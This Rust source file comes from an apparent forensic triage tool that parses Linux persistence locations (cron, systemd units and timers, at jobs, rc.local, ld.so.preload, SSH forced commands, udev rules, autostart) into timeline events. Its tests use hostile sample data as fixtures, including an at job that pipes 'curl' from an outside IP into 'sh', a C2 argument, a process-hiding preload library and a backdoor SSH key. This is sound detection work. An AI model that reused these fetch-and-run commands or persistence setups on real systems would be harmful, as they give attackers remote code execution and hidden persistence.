use crate::utils::{epoch_to_iso, systemtime_to_iso};
use std::fs::{self, File};
use std::io::{BufRead, BufReader};
use std::path::Path;

use crate::parsers::evtx::Event;

/// Parses cron job definition files (/etc/crontab, /etc/cron.d/*, /var/spool/cron/*)
pub fn parse_cron_table_file(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let mut events = Vec::new();
    let file = match File::open(file_path) {
        Ok(f) => f,
        Err(_) => return events,
    };

    let filename = file_path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    // a user's table by the folders right above it (`spool/cron/<user>`, `spool/cron/crontabs/<user>`),
    // not by the word anywhere in the path: the case folder may be called anything
    let is_spool = file_path.components().rev().skip(1).take(3).any(|c| c.as_os_str().to_string_lossy().eq_ignore_ascii_case("spool"));

    let fallback_timestamp = fs::metadata(file_path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(systemtime_to_iso)
        .unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());

    let reader = BufReader::new(file);

    for line_res in reader.lines() {
        let line = match line_res {
            Ok(l) => l,
            Err(_) => continue,
        };

        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with("SHELL=") || trimmed.starts_with("PATH=") || trimmed.starts_with("MAILTO=") || trimmed.starts_with("HOME=") {
            continue;
        }

        // Crontab format in /etc/cron.d: min hour dom mon dow user command
        // User crontab in /var/spool/cron: min hour dom mon dow command
        let tokens: Vec<&str> = trimmed.split_whitespace().collect();

        if is_spool {
            // Format: min hour dom mon dow command
            if tokens.len() >= 6 || (tokens[0].starts_with('@') && tokens.len() >= 2) {
                let (user, cmd_tokens) = if tokens[0].starts_with('@') {
                    (filename.to_string(), &tokens[1..])
                } else {
                    (filename.to_string(), &tokens[5..])
                };

                let command = cmd_tokens.join(" ");
                let process_name = cmd_tokens.first().unwrap_or(&"cron").to_string();

                events.push(Event {
                    source_file: String::new(),
                    timestamp: fallback_timestamp.clone(),
                    computer: computer_name.to_string(),
                    artifact: "linux:cron:scheduled_job".to_string(),
                    event_id: 0,
                    pid: 0,
                    subject_username: user.clone(),
                    target_username: user,
                    processname: process_name,
                    commandline: Some(format!("User Cron: {} (Spool: {})", command, filename)),
                    parentprocessname: "crond".to_string(),
                    meta: None,
                });
            }
        } else {
            // System cron.d format: min hour dom mon dow USER command
            // `@reboot root /tmp/.x/run.sh` has no five time fields
            let at = tokens[0].starts_with('@');
            if tokens.len() >= 7 || (at && tokens.len() >= 3) {
                let first = if at { 1 } else { 5 };
                let user = tokens[first].to_string();
                let command = tokens[first + 1..].join(" ");
                let process_name = tokens.get(first + 1).unwrap_or(&"cron").to_string();

                events.push(Event {
                    source_file: String::new(),
                    timestamp: fallback_timestamp.clone(),
                    computer: computer_name.to_string(),
                    artifact: "linux:cron:scheduled_job".to_string(),
                    event_id: 0,
                    pid: 0,
                    subject_username: user.clone(),
                    target_username: user,
                    processname: process_name,
                    commandline: Some(format!("System Cron.d: {} (File: {})", command, filename)),
                    parentprocessname: "crond".to_string(),
                    meta: None,
                });
            }
        }
    }

    events
}

/// Parses systemd service unit files (/etc/systemd/system/*.service)
pub fn parse_systemd_service_file(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let mut events = Vec::new();
    let file = match File::open(file_path) {
        Ok(f) => f,
        Err(_) => return events,
    };

    let filename = file_path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    let fallback_timestamp = fs::metadata(file_path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(systemtime_to_iso)
        .unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());

    let reader = BufReader::new(file);
    let mut exec_starts = Vec::new();
    let mut user = "root".to_string();
    let mut description = String::new();

    for line_res in reader.lines() {
        let line = match line_res {
            Ok(l) => l,
            Err(_) => continue,
        };

        let trimmed = line.trim();
        if trimmed.starts_with("ExecStart=") || trimmed.starts_with("ExecStartPre=") || trimmed.starts_with("ExecStartPost=") {
            // everything after the first `=`: the command has its own (`--c2=1.2.3.4`)
            if let Some((_, cmd)) = trimmed.split_once('=') {
                exec_starts.push(cmd.trim().to_string());
            }
        } else if trimmed.starts_with("User=") {
            if let Some((_, u)) = trimmed.split_once('=') {
                user = u.trim().to_string();
            }
        } else if trimmed.starts_with("Description=") {
            if let Some((_, d)) = trimmed.split_once('=') {
                description = d.trim().to_string();
            }
        }
    }

    for exec in exec_starts {
        let proc_name = exec.split_whitespace().next().unwrap_or(&exec).to_string();
        events.push(Event {
            source_file: String::new(),
            timestamp: fallback_timestamp.clone(),
            computer: computer_name.to_string(),
            artifact: "linux:systemd:service".to_string(),
            event_id: 0,
            pid: 0,
            subject_username: user.clone(),
            target_username: user.clone(),
            processname: proc_name,
            commandline: Some(format!("Systemd Unit: {} (Desc: {}, Exec: {})", filename, description, exec)),
            parentprocessname: "systemd".to_string(),
            meta: None,
        });
    }

    events
}

/// `/var/lib/systemd/timers/stamp-<unit>.timer`: systemd touches the stamp when a persistent
/// timer fires, so its modification time is the last trigger of that unit.
pub fn parse_timer_stamp(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let name = file_path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    let unit = name.trim_start_matches("stamp-").to_string();
    let Some(ts) = fs::metadata(file_path).ok().and_then(|m| m.modified().ok()).map(systemtime_to_iso) else {
        return Vec::new();
    };
    vec![Event {
        source_file: String::new(),
        timestamp: ts,
        computer: computer_name.to_string(),
        artifact: "linux:systemd:timer_triggered".to_string(),
        event_id: 0,
        pid: 0,
        subject_username: "root".to_string(),
        target_username: "root".to_string(),
        processname: unit.trim_end_matches(".timer").to_string(),
        commandline: Some(format!("systemd timer last fired: {} (stamp file time)", unit)),
        parentprocessname: "systemd".to_string(),
        meta: None,
    }]
}

/// `*.timer` units (`/etc/systemd/system`): what they run and when. The row time is the unit
/// file's modification time (when the timer was installed or changed).
pub fn parse_timer_unit(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let Ok(text) = fs::read_to_string(file_path) else { return Vec::new() };
    let filename = file_path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    let Some(ts) = fs::metadata(file_path).ok().and_then(|m| m.modified().ok()).map(systemtime_to_iso) else {
        return Vec::new();
    };
    let mut schedule: Vec<String> = Vec::new();
    let mut unit = String::new();
    let mut description = String::new();
    for line in text.lines() {
        let t = line.trim();
        if let Some((k, v)) = t.split_once('=') {
            match k.trim() {
                "OnCalendar" | "OnBootSec" | "OnStartupSec" | "OnUnitActiveSec" | "OnActiveSec" | "OnUnitInactiveSec" => {
                    schedule.push(format!("{}={}", k.trim(), v.trim()))
                }
                "Unit" => unit = v.trim().to_string(),
                "Description" => description = v.trim().to_string(),
                _ => {}
            }
        }
    }
    if unit.is_empty() {
        unit = format!("{}.service", filename.trim_end_matches(".timer"));
    }
    vec![Event {
        source_file: String::new(),
        timestamp: ts,
        computer: computer_name.to_string(),
        artifact: "linux:systemd:timer".to_string(),
        event_id: 0,
        pid: 0,
        subject_username: "root".to_string(),
        target_username: "root".to_string(),
        processname: unit,
        commandline: Some(format!("systemd timer {}: {} ({})", filename, schedule.join(", "), description)),
        parentprocessname: "systemd".to_string(),
        meta: None,
    }]
}

/// Parses running_processes_full_paths.txt to detect deleted binaries executing in memory
pub fn parse_running_processes_paths(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let mut events = Vec::new();
    let file = match File::open(file_path) {
        Ok(f) => f,
        Err(_) => return events,
    };

    let fallback_timestamp = fs::metadata(file_path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(systemtime_to_iso)
        .unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());

    let reader = BufReader::new(file);

    for line_res in reader.lines() {
        let line = match line_res {
            Ok(l) => l,
            Err(_) => continue,
        };

        // Format: lrwxrwxrwx 1 root root 0 Sep 26 00:14 /proc/10615/exe -> /bin/bash (deleted)
        if line.contains("-> ") {
            let parts: Vec<&str> = line.split("-> ").collect();
            if parts.len() >= 2 {
                let target = parts[1].trim();

                let is_deleted = target.contains("(deleted)");
                let is_suspicious_path = target.starts_with("/tmp/") || target.starts_with("/dev/shm/") || target.starts_with("/var/tmp/");

                if is_deleted || is_suspicious_path {
                    let pid_part = parts[0].split("/proc/").nth(1).and_then(|s| s.split('/').next()).unwrap_or("0");
                    let pid: u32 = pid_part.parse().unwrap_or(0);

                    let artifact_label = if is_deleted {
                        "linux:process:deleted_binary_in_memory"
                    } else {
                        "linux:process:temp_path_execution"
                    };

                    events.push(Event {
                        source_file: String::new(),
                        timestamp: fallback_timestamp.clone(),
                        computer: computer_name.to_string(),
                        artifact: artifact_label.to_string(),
                        event_id: 0,
                        pid,
                        subject_username: "root".to_string(),
                        target_username: "root".to_string(),
                        processname: target.split_whitespace().next().unwrap_or(target).to_string(),
                        commandline: Some(format!("Executing Binary Link: {}", target)),
                        parentprocessname: String::new(),
                        meta: None,
                    });
                }
            }
        }
    }

    events
}

/// The other places a Linux host is told to run something, beside cron tables and units.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Startup {
    /// `/var/spool/at/a0000101a2b3c4`, `/var/spool/cron/atjobs/...`: a job queued with `at`
    AtJob,
    /// `/etc/rc.local`, `/etc/rc.d/rc.local`: run once at the end of boot
    RcLocal,
    /// `/etc/ld.so.preload`: libraries loaded into every program
    LdPreload,
    /// `/etc/profile.d/*.sh`: sourced by every login shell
    ProfileD,
    /// `~/.config/autostart/*.desktop`, `/etc/xdg/autostart/*.desktop`: started with the desktop session
    Autostart,
    /// `~/.ssh/authorized_keys` lines with `command="..."`: what runs when that key logs in
    ForcedCommand,
    /// `/etc/udev/rules.d/*.rules` lines with `RUN+=`: run when a device appears
    UdevRun,
    /// `/etc/cron.{hourly,daily,weekly,monthly}/*`: scripts run by their folder
    PeriodicScript,
}

/// Which of those a path is, by its name and where it sits.
pub fn startup_kind(path: &Path) -> Option<Startup> {
    let comps = crate::parsers::linux::lower_components(path);
    let n = comps.len();
    if n < 2 {
        return None;
    }
    let (name, parent) = (comps[n - 1].as_str(), comps[n - 2].as_str());
    let grand = if n >= 3 { comps[n - 3].as_str() } else { "" };
    if name.starts_with('.') && name != ".placeholder" && !matches!(parent, ".ssh") {
        return None;
    }
    // an at job is `a` (or `b`, `=`), five hex digits of job number, eight of minutes since 1970
    let at_name = name.len() == 14 && name[1..].bytes().all(|b| b.is_ascii_hexdigit());
    if at_name && ((parent == "at" && grand == "spool") || parent == "atjobs" || (parent == "spool" && grand == "at")) {
        return Some(Startup::AtJob);
    }
    if name == "rc.local" && (parent == "etc" || parent == "rc.d") {
        return Some(Startup::RcLocal);
    }
    if name == "ld.so.preload" && parent == "etc" {
        return Some(Startup::LdPreload);
    }
    if parent == "profile.d" && grand == "etc" && (name.ends_with(".sh") || name.ends_with(".csh")) {
        return Some(Startup::ProfileD);
    }
    if parent == "autostart" && name.ends_with(".desktop") && (grand == ".config" || grand == "xdg") {
        return Some(Startup::Autostart);
    }
    if (name == "authorized_keys" || name == "authorized_keys2") && parent == ".ssh" {
        return Some(Startup::ForcedCommand);
    }
    if parent == "rules.d" && grand == "udev" && name.ends_with(".rules") && comps.iter().any(|c| c == "etc") {
        return Some(Startup::UdevRun);
    }
    if matches!(parent, "cron.hourly" | "cron.daily" | "cron.weekly" | "cron.monthly") && grand == "etc" && name != ".placeholder" && name != "0anacron" {
        return Some(Startup::PeriodicScript);
    }
    None
}

/// The rows of one of those files. Nothing in them says when the thing ran: the row is the
/// file's last write (when it was put there), except an `at` job, whose name carries the
/// time it is to run.
pub fn parse_startup_file(file_path: &Path, computer_name: &str, kind: Startup) -> Vec<Event> {
    let Ok(raw) = fs::read(file_path) else { return Vec::new() };
    let text = String::from_utf8_lossy(&raw);
    let written = fs::metadata(file_path).ok().and_then(|m| m.modified().ok()).map(systemtime_to_iso).unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());
    let name = file_path.file_name().and_then(|n| n.to_str()).unwrap_or("").to_string();
    let home_user = crate::parsers::linux::histories::infer_user_from_history_path(file_path);
    let row = |artifact: &str, timestamp: String, user: &str, program: String, said: String, parent: &str| Event {
        source_file: String::new(),
        timestamp,
        computer: computer_name.to_string(),
        artifact: artifact.to_string(),
        event_id: 0,
        pid: 0,
        subject_username: user.to_string(),
        target_username: user.to_string(),
        processname: program,
        commandline: Some(said),
        parentprocessname: parent.to_string(),
        meta: None,
    };
    let first_word = |c: &str| c.split_whitespace().next().unwrap_or("").trim_matches('"').to_string();
    let code = |l: &&str| !l.trim().is_empty() && !l.trim_start().starts_with('#');
    match kind {
        Startup::AtJob => {
            // the last eight hex digits are minutes since 1970: when the job is to run
            let when = i64::from_str_radix(&name[name.len() - 8..], 16).ok().and_then(|minutes| epoch_to_iso(minutes * 60, 0)).unwrap_or(written);
            let uid = text.lines().find_map(|l| l.strip_prefix("# atrun uid=")).and_then(|r| r.split_whitespace().next()).map(|u| format!("uid={}", u)).unwrap_or_default();
            // at writes the environment, then the job itself as a here-document for the shell
            let lines: Vec<&str> = text.lines().collect();
            let body: Vec<&str> = match lines.iter().position(|l| l.contains("<<")) {
                Some(at) => {
                    let mark = lines[at].rsplit("<<").next().unwrap_or("").trim().trim_matches('\'').trim_matches('"').to_string();
                    lines[at + 1..].iter().copied().take_while(|l| mark.is_empty() || l.trim() != mark).filter(code).collect()
                }
                None => lines.iter().copied().filter(code).filter(|l| !l.contains("export ") && !l.starts_with("umask") && !l.starts_with("cd ")).collect(),
            };
            let command = body.join(" ; ");
            if command.is_empty() {
                return Vec::new();
            }
            vec![row("linux:at:job", when, &uid, first_word(&command), format!("at job {} (queue {}), to run at this time: {}", name, &name[..1], command), "atd")]
        }
        Startup::RcLocal => text
            .lines()
            .filter(code)
            .map(|l| l.trim())
            .filter(|l| !l.starts_with("exit ") && *l != "exit" && !l.starts_with("touch /var/lock/subsys/local"))
            .map(|l| row("linux:startup:rc_local", written.clone(), "root", first_word(l), format!("rc.local, run at the end of every boot: {}", l), "init"))
            .collect(),
        Startup::LdPreload => text
            .split_whitespace()
            .filter(|l| !l.starts_with('#'))
            .map(|lib| row("linux:startup:ld_preload", written.clone(), "root", lib.to_string(), format!("/etc/ld.so.preload: {} is loaded into every program that starts", lib), "ld.so"))
            .collect(),
        Startup::ProfileD => {
            let lines = text.lines().filter(code).count();
            vec![row("linux:startup:profile_d", written, "root", format!("/etc/profile.d/{}", name), format!("Sourced by every login shell ({} line(s))", lines), "login shell")]
        }
        Startup::Autostart => {
            let get = |key: &str| text.lines().find_map(|l| l.trim().strip_prefix(key)).map(|v| v.trim().to_string());
            let Some(exec) = get("Exec=") else { return Vec::new() };
            let hidden = get("Hidden=").is_some_and(|v| v.eq_ignore_ascii_case("true"));
            vec![row(
                "linux:startup:autostart",
                written,
                &home_user,
                first_word(&exec),
                format!("Desktop autostart {}{}: {}", name, if hidden { " (hidden: switched off)" } else { "" }, exec),
                "desktop session",
            )]
        }
        Startup::ForcedCommand => text
            .lines()
            .filter(code)
            .filter_map(|l| {
                // options come before the key type: command="...",no-pty ssh-ed25519 AAAA... comment
                let at = l.find("command=\"")?;
                let rest = &l[at + 9..];
                let mut end = None;
                let mut prev = '\0';
                for (i, c) in rest.char_indices() {
                    if c == '"' && prev != '\\' {
                        end = Some(i);
                        break;
                    }
                    prev = c;
                }
                let command = rest[..end?].replace("\\\"", "\"");
                let comment = l.split_whitespace().last().unwrap_or("");
                Some(row("linux:startup:ssh_forced_command", written.clone(), &home_user, first_word(&command), format!("authorized_keys: the key '{}' runs this when it logs in: {}", comment, command), "sshd"))
            })
            .collect(),
        Startup::UdevRun => text
            .lines()
            .filter(code)
            .flat_map(|l| l.split(',').filter_map(|part| part.trim().strip_prefix("RUN+=").or_else(|| part.trim().strip_prefix("RUN=")).map(|v| v.trim().trim_matches('"').to_string())).collect::<Vec<_>>())
            .filter(|c| !c.is_empty())
            .map(|c| row("linux:startup:udev_run", written.clone(), "root", first_word(&c), format!("udev rule {}: run when a matching device appears: {}", name, c), "systemd-udevd"))
            .collect(),
        Startup::PeriodicScript => {
            let folder = file_path.parent().and_then(|p| p.file_name()).and_then(|n| n.to_str()).unwrap_or("cron").to_string();
            vec![row("linux:cron:periodic_script", written, "root", format!("/etc/{}/{}", folder, name), format!("Script run by cron every {}", folder.trim_start_matches("cron.").trim_end_matches("ly").replace("dai", "day")), "crond")]
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn test_parse_cron_d() {
        let temp_file = std::env::temp_dir().join(format!("test_crond_{}.txt", std::process::id()));
        {
            let mut f = File::create(&temp_file).unwrap();
            writeln!(f, "SHELL=/bin/bash").unwrap();
            writeln!(f, "* * * * * root /tmp/.rcr/run_dumps.sh").unwrap();
        }

        let events = parse_cron_table_file(&temp_file, "TESTHOST");
        let _ = std::fs::remove_file(&temp_file);

        assert_eq!(events.len(), 1);
        assert_eq!(events[0].processname, "/tmp/.rcr/run_dumps.sh");
        assert_eq!(events[0].subject_username, "root");
        assert!(events[0].commandline.as_ref().unwrap().contains("/tmp/.rcr/run_dumps.sh"));
    }
}

#[cfg(test)]
mod review_tests {
    use super::*;
    use std::io::Write;

    fn temp(name: &str, text: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("caarea_pers_{}_{}", std::process::id(), name));
        let _ = std::fs::create_dir_all(&dir);
        let p = dir.join(name);
        File::create(&p).unwrap().write_all(text.as_bytes()).unwrap();
        p
    }

    #[test]
    fn a_reboot_line_of_cron_d_is_a_job() {
        let p = temp("crontab", "@reboot root /tmp/.x/run.sh --quiet\n");
        let events = parse_cron_table_file(&p, "H");
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].subject_username, "root");
        assert_eq!(events[0].processname, "/tmp/.x/run.sh");
    }

    #[test]
    fn exec_start_keeps_what_follows_its_own_equals_signs() {
        let p = temp("evil.service", "[Unit]\nDescription=a=b\n[Service]\nExecStart=/usr/bin/env X=1 /tmp/evil --c2=1.2.3.4\n");
        let events = parse_systemd_service_file(&p, "H");
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
        assert!(events.iter().any(|e| e.commandline.as_deref().unwrap_or("").contains("/usr/bin/env X=1 /tmp/evil --c2=1.2.3.4")), "{events:?}");
    }
}

#[cfg(test)]
mod startup_tests {
    use super::*;

    fn put(rel: &str, text: &str) -> (std::path::PathBuf, std::path::PathBuf) {
        let root = std::env::temp_dir().join(format!("caarea_startup_{}_{}", std::process::id(), rel.replace('/', "_")));
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, text).unwrap();
        (root, p)
    }

    fn rows(rel: &str, text: &str) -> Vec<Event> {
        let (root, p) = put(rel, text);
        let kind = startup_kind(&p).unwrap_or_else(|| panic!("{} is not a startup file", rel));
        let out = parse_startup_file(&p, "web01", kind);
        let _ = std::fs::remove_dir_all(root);
        out
    }

    #[test]
    fn an_at_job_runs_at_the_time_in_its_name() {
        // 0x01b2e0a0 minutes since 1970
        let r = rows("var/spool/at/a0000301b2e0a0", "#!/bin/sh\n# atrun uid=1000 gid=1000\n# mail alice 0\numask 22\ncd /home/alice || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITER5b3c'\ncurl -s http://198.51.100.7/x | sh\n\nmarcinDELIMITER5b3c\n");
        assert_eq!(r.len(), 1);
        assert_eq!((r[0].artifact.as_str(), r[0].processname.as_str(), r[0].subject_username.as_str()), ("linux:at:job", "curl", "uid=1000"));
        assert_eq!(r[0].timestamp, epoch_to_iso(0x01b2e0a0 * 60, 0).unwrap());
        assert!(r[0].commandline.as_deref().unwrap().ends_with("to run at this time: curl -s http://198.51.100.7/x | sh"));
    }

    #[test]
    fn what_starts_with_the_boot_the_shell_the_desktop_a_key_and_a_device() {
        let r = rows("etc/rc.local", "#!/bin/sh -e\n# comment\n/opt/.x/agent --daemon\nexit 0\n");
        assert_eq!((r.len(), r[0].processname.as_str()), (1, "/opt/.x/agent"));
        let r = rows("etc/ld.so.preload", "/usr/lib/libprocesshider.so\n");
        assert_eq!((r[0].artifact.as_str(), r[0].processname.as_str()), ("linux:startup:ld_preload", "/usr/lib/libprocesshider.so"));
        let r = rows("etc/profile.d/zz-env.sh", "export A=1\n/tmp/.b &\n");
        assert_eq!((r.len(), r[0].processname.as_str()), (1, "/etc/profile.d/zz-env.sh"));
        let r = rows("home/alice/.config/autostart/update.desktop", "[Desktop Entry]\nType=Application\nExec=/home/alice/.local/bin/upd --quiet\n");
        assert_eq!((r[0].artifact.as_str(), r[0].processname.as_str(), r[0].subject_username.as_str()), ("linux:startup:autostart", "/home/alice/.local/bin/upd", "alice"));
        let r = rows("home/alice/.ssh/authorized_keys", "ssh-ed25519 AAAAC3Nz plain@key\ncommand=\"/usr/bin/python3 -c \\\"import os\\\"\",no-pty ssh-rsa AAAAB3Nz backdoor@x\n");
        assert_eq!(r.len(), 1, "a key with no command is not a row");
        assert_eq!(r[0].processname, "/usr/bin/python3");
        assert!(r[0].commandline.as_deref().unwrap().contains("'backdoor@x' runs this when it logs in: /usr/bin/python3 -c \"import os\""));
        let r = rows("etc/udev/rules.d/99-x.rules", "ACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"/usr/local/bin/x.sh %k\"\n");
        assert_eq!((r[0].artifact.as_str(), r[0].processname.as_str()), ("linux:startup:udev_run", "/usr/local/bin/x.sh"));
        let r = rows("etc/cron.daily/logrotate", "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n");
        assert_eq!((r[0].artifact.as_str(), r[0].processname.as_str()), ("linux:cron:periodic_script", "/etc/cron.daily/logrotate"));
        assert!(r[0].commandline.as_deref().unwrap().ends_with("every day"));
    }

    #[test]
    fn other_files_of_those_names_are_left_alone() {
        for p in ["home/alice/notes/rc.local", "var/lib/x/authorized_keys", "usr/lib/udev/rules.d/60-x.rules", "etc/cron.daily/.placeholder", "home/a/autostart/x.desktop"] {
            assert_eq!(startup_kind(Path::new(p)), None, "{p}");
        }
    }
}
